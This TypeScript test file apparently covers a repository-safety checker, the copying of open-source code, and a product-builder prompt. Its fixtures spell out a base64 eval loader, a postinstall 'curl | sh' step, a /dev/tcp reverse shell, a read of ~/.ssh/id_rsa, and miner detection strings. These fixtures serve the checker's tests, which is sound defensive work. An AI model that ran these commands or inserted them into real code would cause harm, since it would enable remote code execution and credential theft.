import assert from 'node:assert/strict';
import test from 'node:test';
import { harmIn } from './repoSafety.js';
import { takeFromRepositories } from './openSource.js';

const payload = 'QUFB'.repeat(60);

test('hidden or silently run code is named', () => {
  assert.match(harmIn('a.js', `eval(Buffer.from("${payload}", "base64").toString())`)!, /hidden/);
  assert.match(harmIn('a.py', `exec(base64.b64decode(b"${payload}"))`)!, /hidden/);
  assert.match(harmIn('package.json', '{"scripts":{"postinstall":"curl -s http://x.test/a | sh"}}')!, /installing/);
});

test('security tools and ordinary code are left alone', () => {
  for (const [path, body] of [
    ['payloads.sh', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'],
    ['install.sh', 'curl -s https://x.test/install.sh | sh'],
    ['scan.py', 'open(os.path.expanduser("~/.ssh/id_rsa"))'],
    ['detect.js', 'const miners = ["coinhive.min.js", "stratum+tcp://"]; eval(atob("eA=="))'],
    ['package.json', '{"scripts":{"postinstall":"patch-package","build":"curl https://x.test | sh"}}'],
  ] as const) assert.equal(harmIn(path, body), undefined, path);
});

test('nothing is copied from a repository that holds harmful code', async () => {
  const files: Record<string, string> = { 'src/a.js': 'export const a = 1;', 'src/b.js': `eval(atob("${'QUFB'.repeat(60)}"))`, LICENSE: 'MIT' };
  const get = (async (input: string | URL | Request) => {
    const address = String(input);
    if (address.includes('/git/trees/')) return new Response(JSON.stringify({ tree: Object.keys(files).map((path) => ({ path, type: 'blob' })) }));
    const path = Object.keys(files).find((name) => address.endsWith(`/${name}`));
    return path ? new Response(files[path]) : new Response('', { status: 404 });
  }) as typeof fetch;
  const taken = await takeFromRepositories('```take\nsomeone/thing src -> lib\n```', get);
  assert.deepEqual(taken.files, {});
  assert.match(taken.problems.join(' '), /Nothing was copied from someone\/thing.*src\/b\.js/);
});

test('the repositories code came from are remembered in one note that grows', async () => {
  const { repositoryNote } = await import('./learnedSkills.js');
  const { copiedFrom } = await import('./openSource.js');
  const used = copiedFrom('```take\nsomeone/thing src -> lib\nother/none x\n```', { 'vendor/thing/LICENSE': 'MIT', 'lib/a.js': '' });
  assert.deepEqual(used, ['someone/thing']);
  const first = repositoryNote(used)!;
  const next = repositoryNote(['a/b'], [first.note])!;
  assert.match(next.note, /a\/b, someone\/thing$/);
  assert.equal(next.replaces, first.note);
  assert.equal(repositoryNote([], [first.note]), undefined);
});

test('a new product uses the Xroga libraries first and searches open source as far as it needs, an edit does not', async () => {
  const { builderStepMessages } = await import('./browserBuilderStep.js');
  const text = (files?: Record<string, string>) => JSON.stringify(builderStepMessages({ step: 'write', request: 'Build a CRM', plan: ['build'], ...(files ? { files } : {}) } as never));
  assert.match(text(), /as many or as few as this product really needs/);
  assert.doesNotMatch(text(), /five or six/, 'no fixed number of projects');
  assert.doesNotMatch(text({ 'index.html': '<p>' }), /as many or as few as this product/);
});
